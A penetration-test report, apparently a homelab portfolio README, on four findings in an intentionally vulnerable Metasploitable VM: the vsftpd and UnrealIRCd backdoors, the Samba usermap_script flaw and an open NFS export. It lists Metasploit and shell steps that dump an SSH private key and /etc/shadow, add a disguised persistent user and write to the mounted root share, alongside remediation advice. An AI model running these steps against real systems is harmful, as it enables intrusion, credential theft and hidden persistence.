<!-- ============ BANNER ============ -->
<div align="center">

<a href="https://git.io/typing-svg">
  <img src="https://readme-typing-svg.demolab.com?font=Fira+Code&weight=200&size=55&pause=2000&color=007BFF&center=true&vCenter=true&&height=300&width=1500&lines=%24+Vulnerability+Assessment+Report;" 
    alt="Typing SVG" />
</a>

</div>

**Disclaimer:** 

This assessment was performed against an intentionally vulnerable virtual machine (Metasploitable) in an isolated, self-owned lab network. No production systems or third-party assets were tested. Nothing in this repository should be used against systems you do not own or have explicit written permission to test. 

---

## `> Executive Summary`

```bash
Assesor:         Madimetja Komape 
Engagement:      Internal Penetration Test, Metasploitable Homelab 
Scope:           Network and service assessment of a single intentionally vulnerable machine on an isolated lab environment 
Methadology:     PTES (Penetration Testing Execution Standard) 
```

For this project, I assessed the security of a Metasploitable virtual machine using a hybrid approach of **manual testing** (enumeration, exploitation, and validation) and **automated scanning with Tenable Nessus**. All testing was done in an isolated network with no connection to production systems.

---

## `> Risk Rating Definitions`

| Rating | Definition |
|--------|------------|
| **Critical** | These are trivially exploitable flaws that can give an unauthenticated attacker full control of the host. They typically require little skill, use publicly available exploits, and demands immediate remediation. |
| **High** | These have potential for an attacker to gain unauthorized access, control, alter, or delete data and system resources. They may require some conditions or additional steps to reach full compromise. |
| **Medium** | These are weaknesses that are not directly exploitable for full compromise but, combined with other factors, could lead to compromise of the host or its data. |
| **Low** | These have very low likelihood or very low impact of exploitation.  |
| **Informational** | These are not directly exploitable but deviates from security best practice or aids reconnaissance. |

---

## `> Findings`

### Finding 1: `vsftpd 2.3.4 Backdoor`

**Risk Rating:** ` Critical `

**CVE:** [CVE-2011-2523](https://nvd.nist.gov/vuln/detail/cve-2011-2523)

**Description:** 

The machine uses an outdated version of the vsftpd (Very Secure FTP Daemon) service that has an intentionally injected a backdoor vulnerability in the source code packages. 


### `$ Reproduction Steps:`

1. **Reconnaissance:** Perform a **Service & Version** scan using Nmap to identify open ports and services on the target machine.
   ```bash
   Terminal Commands:
   
   i. nmap -sV <Target Machine IP> -T4

   Notes:
   
   - Observe that the Nmap scan provides an array of open ports and running services, along with the service versions.
   - Note that FTP (File Transfer Protocol) port 21 is open and running the outdated vsftpd-version 2.3.4
   ```
  <p align="center">
  <img src="./vsftpd_Screenshots/Nmap_Port_Service_&_Version_Scan.png" alt="Nmap Scan Results" width="900" />
</p>
   
2. **Weaponisation:** Launch Metasploit Framework and find the `vsftpd_234_backdoor` exploit.
   ```bash
   Terminal Commands:
   
   i.   msfconsole
   ii.  search vsftpd

   Notes:
   
   - Note the publicly available Backdoor Command Execution Exploit for vsftpd 2.3.4
   ```
   <p align="center">
    <img src="./vsftpd_Screenshots/Finding_vsftpd_exploit_on_Metasploit_Framework.png" alt="Metasploit Framework" width="900" />
</p>

3. **Exploitation:** Use the available `vsftpd_234_backdoor` module, and set the necessary parameters for execution, execute the exploit.
    ```bash
   Terminal Commands:
   
   i.    use 1
   ii.   set RHOSTS <Target Machine IP>
   iii.  set LHOST <Attacker Machine IP>
   iv.   run

   Notes:
   
   - Observe that the backdoor exploit triggers the vulnerability in vsftpd that creates a session for the attacker and grants shell access, allowing for command execution on the target machine.
   ```
   <p align="center">
    <img src="./vsftpd_Screenshots/Use_of_vsftpd_234_backdoor_exploit.png" alt="Nmap Scan Results" width="900" />
</p>
    
4. **Post Exploitation:** Use the available reverse shell to navigate the machine file system, find and enumerate sensitive user or system data.
    ```bash
   Terminal Commands:
   
   i.    ls
   ii.   pwd
   iii.  cd /home/msfadmin 
   iv.   ls .ssh
   v.    cat .ssh/id_rsa         (Dump ssh private key)
   ```
   <p align="center">
    <img src="./vsftpd_Screenshots/File_system_enumeration.png" alt="File System Enumeration" width="900" />
     
    <img src="./vsftpd_Screenshots/Sensitive_ssh_file_enumeration.png" alt="File Enumeration" width="900" />

    <img src="./vsftpd_Screenshots/Dumping_ssh_private_key.png" alt="Credential Dump" width="900" />
</p>
    
### `$ Business Impact:`

An attacker could take complete control of the server, using only a publicly available exploit. Because vsftpd runs with root privileges, the attacker would gain unrestricted access to everything on the system, including customer data, credentials, configuration files, and private keys, and could modify or delete data, install persistent backdoors, or deploy ransomware that disrupts operations. A compromised host would also allow the attacker to establish a trusted foothold to move laterally and attack other systems on the internal network. A breach through this vector could trigger regulatory non-compliance, legal costs, and a loss of customer trust.

### `$ Remediation:`

- **Upgrade** to a current, supported vsftpd release from a trusted source.
- **Verify software integrity** before installing, using vendor-provided checksums or GPG signatures, and avoid downloading binaries or source from unofficial mirrors.
- **Replace plain FTP** with an encrypted alternative such as SFTP or FTPS, since FTP sends credentials and data in cleartext.
- **Apply least privilege:** run network services as unprivileged users and enable chroot or sandboxing options so a compromise does not automatically become root access.

### `~ Recommended Frameworks`

**NIST**
- SP 800-40 Rev. 4: Guide to Enterprise Patch Management Planning (https://csrc.nist.gov/publications/detail/sp/800-40/rev-4/final)
- SP 800-53 Rev. 5: Security and Privacy Controls (https://csrc.nist.gov/publications/detail/sp/800-53/rev-5/final)

**OWASP**
- Top 10 2025, A03: Software Supply Chain Failures (https://owasp.org/Top10/2025/A03_2025-Software_Supply_Chain_Failures/)
- Top 10 2021, A06: Vulnerable and Outdated Components (https://owasp.org/Top10/2021/A06_2021-Vulnerable_and_Outdated_Components/)

---

### Finding 2 (NESSUS): `Samba`

**Risk Rating:** ` High `

**CVE:** [CVE-2007-2447](https://nvd.nist.gov/vuln/detail/cve-2007-2447)

**Description:** 

**Identified Nessus Vulnerability Description:** The version of Samba, a CIFS/SMB server for Linux and Unix, running on the remote host is affected by a flaw, known as `Badlock`, that exists in the Security Account Manager (SAM) and Local Security Authority (Domain Policy) (LSAD) protocols due to improper authentication level negotiation over Remote Procedure Call (RPC) channels.

**Exploited Vulnerability Description:** The remote host is running a version of Samba (3.0.0 through 3.0.25rc3) that is vulnerable to a command execution flaw in the "username map script" feature, tracked as CVE-2007-2447. When this option is enabled, Samba passes the username supplied during authentication to an external script without properly sanitizing it.

### `$ Reproduction Steps:`

1. **Reconnaissance:** Perform a **Basic Host** scan using Tenable Nessus to identify all available vulnerabilites on the target machine, and observe all the returned vulnerabilities from informational to critical.
  
  <p align="center">
  <img src="./Samba_Badlock_Screenshots/Nessus_Scan_Results.png" alt="Nessus Scan Results" width="900" />
</p>

- Select the ` Samba Badlock Vulnerability ` in the scan results and observe all key details including the Description, SMB Version, Risk Information, and Vulnerability Information.
  
  <p align="center">
  <img src="./Samba_Badlock_Screenshots/Samba_Badlock_Vulnerability_Details.png" alt="Samba Badlock Vulnerability Details" width="900" />
</p>

- Launch Metasploit Framework and find a Samba version scanner to identify the version information of the Samba service running on the machine.
   ```bash
   Terminal Commands:
   
   i.     msfconsole
   ii.    search scanner/smb
   iii.   use 16
   iv.    set RHOST <Target Machine IP>
   v.     exploit

   Notes

   - Note that the actual version number does not appear.

   ```
  <p align="center">
  <img src="./Samba_Badlock_Screenshots/Find_Samba_Version_Scanner.png" alt="Find Samba Version Scanner" width="900" />

  <img src="./Samba_Badlock_Screenshots/SMB_Version_Scan.png" alt="SMB Version Scan" width="900" />
</p>

- Execute an `smbclient` command to list the shared folders and services available on the remote SMB server without requiring a password, to identify the Samba version
   ```bash
   Terminal Commands:
   
   i.  smbclient -L //<Target Machine IP> -N

   Notes

   - Note that the target machine is running Samba version 3.0.20-Debian

   ```

  <p align="center">
  <img src="./Samba_Badlock_Screenshots/Samba_Version_Discovery.png" alt="Samba Version Discovery" width="900" />
</p>

2. **Weaponisation:** Launch Metasploit Framework and find the `Samba 3.0.20` exploit.
   ```bash
   Terminal Commands:
   
   i.   msfconsole
   ii.  search Samba 3.0.20-Debian

   Notes:
   
   - Note the publicly available Username Map Script Command Execution Exploit for Samba 3.0.20-Debian

   - Pivot Point: Recognizing that an exploit for the Samba Badlock vulnerability is not available in Metasploit, hence a pivot to Samba Username Map Script Vulnerability. 
   ```
   <p align="center">
    <img src="./Samba_Badlock_Screenshots/Samba_3.0.20_Exploit.png" alt="Samba 3.0.20 Exploit" width="900" />

    <img src="./Samba_Badlock_Screenshots/Usermap_Script_Command_Eexecution_Exploit.png" alt="Usermap Script Command Eexecution Exploit" width="900" />
</p>
</p>

3. **Exploitation:** Use the available `usermap_script` module, and set the necessary parameters for execution, execute the exploit.
    ```bash
   Terminal Commands:
   
   i.    use 1
   ii.   set RHOSTS <Target Machine IP>
   iii.  run

   Notes:
   
   - Observe that the backdoor exploit triggers the vulnerability in Samba 3.0.20-Debian that creates a session for the attacker allowing for command execution on the target machine.
   ```
   <p align="center">
   <img src="./Samba_Badlock_Screenshots/Configuring_Exploit_Parameters.png" alt="Configuring Exploit Parameters" width="900" />
   
   <img src="./Samba_Badlock_Screenshots/Samba_Vulnerability_Exploitation.png" alt="Samba Vulnerability Exploitation" width="900" />
</p>
    
4. **Post Exploitation:** Use the available shell to navigate the machine file system, find and enumerate sensitive user or system data.
    ```bash
   Terminal Commands:
   
   i.    whoami                  (Observe that you have root privileges)
   ii.   ls
   iii.  cd etc 
   iv.   cat shadow              (Dump password hashes for local accounts)
   ```
   <p align="center">
     <img src="./Samba_Badlock_Screenshots/Password_Hash_Dump.png" alt="Password Hash Dump" width="900" />
</p>
</p>
    
### `$ Business Impact:`

In a real world scenario, an attacker with network access to the Samba service could execute arbitrary commands on the server by sending a specially crafted username during authentication. Because the Samba service typically runs with root privileges, the attacker would gain full control of the host through a publicly available exploit, with no valid credentials required. From there, the attacker could read, modify, or delete any file on the system, including shared business documents, user data, and stored credentials, and could install persistent backdoors or deploy ransomware that encrypts shared data and disrupts every user who depends on the file server. A compromised file server could also be used as a valuable foothold on the internal network, since it often holds credentials and sits close to many other systems, making lateral movement and wider compromise far easier. A breach of this kind would lead to the loss of confidential information, regulatory non-compliance, operational downtime, and reputational harm.

### `$ Remediation:`

- **Upgrade Samba** to a current, supported release from your operating system's package repository. 
-  **Disable Samba entirely** if the host does not need to share files.
- **Apply least privilege.** Run network services with the minimum privileges required, and use the `guest` and `map to guest` settings carefully so unauthenticated access is not allowed unless there is a clear need.
- **Avoid external scripts in authentication paths.** If a username map script is genuinely required, validate and sanitize all input passed to it, and keep it under change control.
  
### `~ Recommended Frameworks`

**NIST**
- SP 800-40 Rev. 4: Guide to Enterprise Patch Management Planning (https://csrc.nist.gov/publications/detail/sp/800-40/rev-4/final)
- SP 800-53 Rev. 5: Security and Privacy Controls (https://csrc.nist.gov/publications/detail/sp/800-53/rev-5/final)

**OWASP**
- Top 10 2025, A03: Software Supply Chain Failures (https://owasp.org/Top10/2025/A03_2025-Software_Supply_Chain_Failures/)
- Top 10 2021, A06: Vulnerable and Outdated Components (https://owasp.org/Top10/2021/A06_2021-Vulnerable_and_Outdated_Components/)

---

### Finding 3: `UnrealIRCd Backdoor`

**Risk Rating:** ` Critical `

**CVE:** [CVE-2010-2075](https://nvd.nist.gov/vuln/detail/cve-2010-2075)

**Description:** 

The machine uses an outdated version of the UnrealIRCd service that contains an externally introduced modification (Trojan Horse) in the DEBUG3_DOLOG_SYSTEM macro, which allows remote attackers to execute arbitrary commands.


### `$ Reproduction Steps:`

1. **Reconnaissance:** Perform a **Service & Version** scan using Nmap to identify open ports and services on the target machine.
   ```bash
   Terminal Commands:
   
   i. nmap -sV <Target Machine IP> -T4

   Notes:
   
   - Observe that the Nmap scan provides an array of open ports and running services, along with the service versions.
   - Note that IRC (Internet Relay Chat) port 6667 is open and running the vulnerable UnrealIRCd 3.2.8.1
   ```
  <p align="center">
  <img src="./UnrealIRCd/Nmap_Port_&_Sevice_Scan.png" alt="Nmap Scan Results" width="900" />
</p>
   
2. **Weaponisation:** Launch Metasploit and find an `UnrealIRCd` exploit.
   ```bash
   Terminal Commands:
   
   i.  msfconsole
   ii. search UnrealIRCd

   Notes:
   
   - Note the publicly available Backdoor Command Execution Exploit for UnrealIRCd on Metasploit
   ```
   <p align="center">
    <img src="./UnrealIRCd/UnrealIRCd_Metasploit_Exploit.png" alt="Metasploit Framework" width="900" />
</p>

- Set the necessary parameters for the module
  
   ```bash
   Terminal Commands:
         
   i.  use 0
   ii. set RHOSTS <Target Machine IP>
      
   ``` 
   <p align="center">
    <img src="./UnrealIRCd/Use_Exploit_&_Set_Remote_Host_Parameter.png" alt="Use_Exploit_&_Set_Parameters" width="900" />
</p>

- Find and use `UserAdd` Payload to create a persistent user on the target machine.
  ```bash
  Terminal Commands:

  i.   show payloads
  ii.  set payload 324                (set the useradd payload for the exploit, instead of a remote shell)
  iii. set USER support               (change the name of the user to a username that resembles a local linux username)

  Notes:

  - The UserAdd payload allows us to add a persistent user on the machine through the backdoor vulnerability, without opening a remote shell.
  ```
<p align="center">
   <img src="./UnrealIRCd/Search_for_Compatible_UnrealIRCd_Payloads.png" alt="Search_for_Compatible_UnrealIRCd_Payloads" width="900" />
</p>
  <p align="center">
    <img src="./UnrealIRCd/Find_UserAdd_Payload.png" alt="Find_UserAdd_Payload" width="900" />
</p>
  <p align="center">
    <img src="./UnrealIRCd/Set_UserAdd_Payload_&_Payload_Parameters.png" alt="Set_UserAdd_Payload" width="900" />
</p>

3. **Exploitation:** Execute the available `UnrealIRCd` exploit, with all necessary parameters and payloads set.

  ```bash
   Terminal Commands:
   
   i. run

   Notes:
   
   - Observe that the backdoor exploit triggers the vulnerability in that creates a persistent user for the attacker, allowing for command execution on the target machine.
  ``` 
   <p align="center">
    <img src="./UnrealIRCd/Run_UnrealIRCd_Exploit.png" alt="Run_UnrealIRCd_Exploit" width="900" />
</p>
    
4. **Post Exploitation:** Connect to the metasploiatble remotely with telnet and login using the persistent user account credentials configured earlier.
    ```bash
   Terminal Commands:
   
   i.  telnet <Target Machine IP>
   ii. whoami  
   ```
   
   <p align="center">
    <img src="./UnrealIRCd/Connect_To_Vulnerable_Server_With_Persistence_Account.png" alt="File System Enumeration" width="900" />
</p>
    
### `$ Business Impact:`

An attacker could run arbitrary commands on the server by sending a single crafted string, using a publicly available exploit. The attacker could use that access to create a persistent user account, which would give them a legitimate-looking way back into the system that survives service restarts, reboots, and even patching of the vulnerable software. The attacker could return at any time, read or alter sensitive data, install additional malware, and quietly use the host to move laterally across the network. Because the access appears as a normal account, it can go unnoticed for weeks or months without account auditing and monitoring, which increases the potential damage and the cost of investigation and recovery. A breach through this could lead to data loss, regulatory non-compliance, extended downtime during incident response, and reputational harm.

### `$ Remediation:`

- **Remove or replace the compromised build** with a current, supported release obtained from the official site.
- **Verify software integrity** before installing, using the vendor's published checksums or signatures, and avoid unofficial mirrors.
- **Remove the service if it isn't needed**; an IRC server rarely has a business purpose on a production host.
- **Run the service as an unprivileged, dedicated user** with no shell and no sudo rights, and use chroot or containerization so a compromise cannot become full system access.

### `~ Recommended Frameworks`

**NIST**
- SP 800-40 Rev. 4: Guide to Enterprise Patch Management Planning (https://csrc.nist.gov/publications/detail/sp/800-40/rev-4/final)
- SP 800-53 Rev. 5: Security and Privacy Controls (https://csrc.nist.gov/publications/detail/sp/800-53/rev-5/final)

**OWASP**
- Top 10 2025, A03: Software Supply Chain Failures (https://owasp.org/Top10/2025/A03_2025-Software_Supply_Chain_Failures/)

---

### Finding 4 (NESSUS): `NFS Shares Vulnerability`

**Risk Rating:** ` High `

**CVE:** [CVE-1999-1546](https://nvd.nist.gov/vuln/detail/cve-1999-1546)

**Description:** 

The machine has a NFS shares misconfiguration where the entire root directory is exported without restricting access by hostname, IP address, or IP range.


### `$ Reproduction Steps:`

1. **Reconnaissance:** Perform a **Basic Host** scan using Tenable Nessus to identify all available vulnerabilites on the target machine, and observe all the returned vulnerabilities from informational to critical.
  
  <p align="center">
  <img src="./NFS_Shares_Screenshots/Nessus_Scan_Results.png" alt="Nessus Scan Results" width="900" />
</p>

- Select the ` NFS Shares Word Readable ` in the scan results and observe all key details including the Description, Risk Information, and Vulnerability Information.
  
  <p align="center">
  <img src="./NFS_Shares_Screenshots/NFS_Vulnerability_Details.png" alt="NFS Vulnerability Details" width="900" />
</p>
   
2. **Weaponisation:** Install ` nfs-common ` packages and create a directory for the mount point.
   ```bash
   Terminal Commands:
   
   i.   sudo apt update
   ii.  sudo apt install nfs-common
   iii. mkdir <Directory Name>

   ```
   <p align="center">
    <img src="./NFS_Shares_Screenshots/NFS_Package_Install.png" alt="NFS Package Install" width="900" />
</p>

3. **Exploitation:** Exploit the NFS shares vulnerability by attaching the shared network folder from machine onto your local machine so you can interact with those files as if they were stored locally on your own hard drive.

  ```bash
   Terminal Commands:
   
   i. sudo mount -t nfs <Target IP>:/target_folder /chosen_local_path_for_mount

  ``` 
   <p align="center">
    <img src="./NFS_Shares_Screenshots/NFS_Shares_Exploit_Execution.png" alt="NFS_Shares_Exploit" width="900" />
</p>
    
4. **Post Exploitation:** Create a malicious file in the shared network folder, and verify file creation in the target folder of the machine.
    ```bash
   Terminal Commands:
   
   i.   cd /chosen_local_path_for_mount
   ii.  ls                                  (enumerate the directory to prove access)
   iii. sudo touch youhavebeenhacked
   ```
   
   <p align="center">
    <img src="./NFS_Shares_Screenshots/Post_Exploitation_File_Upload.png" alt="Post Exploitation File Upload" width="900" />
</p>
   <p align="center">
    <img src="./NFS_Shares_Screenshots/File_Upload_Validation.png" alt="File Upload Validation" width="900" />
</p>
    
### `$ Business Impact:`

An attacker with network access to the NFS service could mount the exported share without authentication and read every file stored on it, which would expose confidential documents, configuration files, backups, and credentials such as SSH keys or password files, depending on what the share contains. Because the share was also writable, an attacker could go beyond stealing data and plant malicious files, such as malware, scripts, or tampered documents, in a location that staff and automated processes already trust. Users or systems that open or run those files could be compromised in turn, turning one misconfigured share into a way to spread across the network. Because NFS traffic is unencrypted and unauthenticated by default, this activity can be hard to distinguish from normal file access without monitoring. In a real world environment breach of this kind could lead to loss of confidential data, corruption of business records, regulatory non compliance, operational disruption, and reputational harm. 

### `$ Remediation:`

- **Apply least privilege to exports,** Use read-only wherever write access isn't needed, and never export the root filesystem (`/`).
- **Enable root squashing.** Use `root_squash` (or `all_squash`) and remove `no_root_squash` so a remote root user is mapped to an unprivileged account.
- **Require authentication and encryption.** Use NFSv4 with Kerberos (`sec=krb5p`) so clients are authenticated and traffic is protected, rather than host-based trust over cleartext NFSv3.
- **Harden the clients' mounts** with `nosuid`, `nodev`, and `noexec` options so files placed on a share cannot be run as privileged programs.
- **Disable NFS entirely** if the host doesn't need to share files.

### `~ Recommended Frameworks`

**NIST**
- SP 800-40 Rev. 4: Guide to Enterprise Patch Management Planning (https://csrc.nist.gov/publications/detail/sp/800-40/rev-4/final)
- SP 800-53 Rev. 5: Security and Privacy Controls (https://csrc.nist.gov/publications/detail/sp/800-53/rev-5/final)
  
---

## Conclusion

In this project I identified vulnerabilities on the machine, spanning the entire risk rating scheme: High, Medium, and Low severities, however the report intentionally details only selected vulnerabilites. Metasploitable is intentionally vulnerable, so these results are expected. They still reflect common real-world failures such as unpatched software, weak credentials, and unnecessary exposed services. Addressing the recommendations above would remove most of the identified risk, and combining automated scanning with manual validation provides the most complete picture of exposure.

